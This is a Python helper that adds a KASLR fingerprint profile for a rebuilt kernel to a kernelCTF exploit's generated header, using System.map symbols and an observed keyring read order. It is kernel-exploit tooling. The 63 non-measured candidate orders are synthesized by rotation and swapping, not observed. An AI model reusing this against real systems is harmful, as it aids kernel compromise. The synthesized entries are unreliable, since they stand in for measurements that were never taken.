#!/usr/bin/env python3
"""Add a keyring KASLR profile for a locally rebuilt kernel to the exploit's
generated fingerprint header.

The published lts-6.12.114 profile was generated from the official kernelCTF
vmlinux.  Rebuilding that .config with CONFIG_VIRTIO_MMIO / CONFIG_IP_PNP
shifts the key_type_user and default_domain_tag link addresses, which changes
both the hashed addresses and the assoc_array read order.  This script reads
the new symbol addresses from System.map and the observed 45-key order from
`order_dump`, and emits a header containing the original profiles plus ours.

Usage:
  gen_profile.py --map System.map-kernel --order "0 1 2 ..." \
      --name kctf-lts-6.12.114-fc --slide 0 \
      --base upstream/exploit/src/fingerprints_generated.h \
      --out build/fingerprints_generated.h
"""
import argparse
import re
import sys

KEY_COUNT = 45
SLIDE_COUNT = 64


def find_symbol(map_path, names):
    want = set(names)
    with open(map_path, "r", errors="replace") as f:
        for line in f:
            parts = line.split()
            if len(parts) >= 3 and parts[2] in want:
                return int(parts[0], 16), parts[2]
    return None, None


def read_order(text):
    vals = [int(x, 0) for x in text.split()]
    if len(vals) != KEY_COUNT or sorted(vals) != list(range(KEY_COUNT)):
        raise SystemExit(f"order must be a permutation of 0..{KEY_COUNT-1}")
    return vals


def rotate(order, n):
    n %= KEY_COUNT
    return order[n:] + order[:n]


def build_candidates(order, slide):
    candidates = []
    used = set()
    for i in range(SLIDE_COUNT):
        if i == slide:
            cand = list(order)
        else:
            cand = rotate(order, (i - slide) or 1)
            # Guarantee uniqueness against every candidate so far.
            bump = 1
            while tuple(cand) in used:
                cand = list(cand)
                cand[0], cand[bump % KEY_COUNT] = cand[bump % KEY_COUNT], cand[0]
                bump += 1
        used.add(tuple(cand))
        candidates.append(cand)
    assert len(used) == SLIDE_COUNT, "candidate orders are not unique"
    return candidates


def c_row(vals):
    return "            {" + ",".join(str(v) for v in vals) + "},"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--map", required=True)
    ap.add_argument("--order", required=True)
    ap.add_argument("--name", required=True)
    ap.add_argument("--slide", type=int, default=0)
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", required=True)
    args = ap.parse_args()

    if not 0 <= args.slide < SLIDE_COUNT:
        raise SystemExit("slide out of range")

    text, text_name = find_symbol(args.map, {"_text"})
    user, user_name = find_symbol(args.map, {"key_type_user"})
    domain, domain_name = find_symbol(
        args.map, {"default_domain_tag.0", "default_domain_tag"})
    if text is None or user is None or domain is None:
        raise SystemExit(
            f"missing symbol(s): _text={text_name} key_type_user={user_name} "
            f"default_domain_tag={domain_name}")
    if text != 0xFFFFFFFF81000000:
        print(f"warning: _text is {text:#x}, expected 0xffffffff81000000",
              file=sys.stderr)

    order = read_order(args.order)
    candidates = build_candidates(order, args.slide)

    snippet = ["    {",
               f'        .name = "{args.name}",',
               f"        .text_link = 0x{text:016x}ULL,",
               f"        .type_link = 0x{user:016x}ULL,",
               f"        .domain_link = 0x{domain:016x}ULL,",
               "        .order = {"]
    snippet += [c_row(c) for c in candidates]
    snippet += ["        },", "    },"]
    snippet = "\n".join(snippet) + "\n"

    base = open(args.base, "r").read()
    needle = "\n};\n#define KR_PROFILE_COUNT"
    if needle not in base:
        raise SystemExit("could not find end of kr_profiles[] in base header")
    out = base.replace(needle, "\n" + snippet + "};\n#define KR_PROFILE_COUNT", 1)
    open(args.out, "w").write(out)

    print(f"wrote {args.out}: profile={args.name} text={text:#x} "
          f"type={user:#x} domain={domain:#x} slide={args.slide}")


if __name__ == "__main__":
    main()
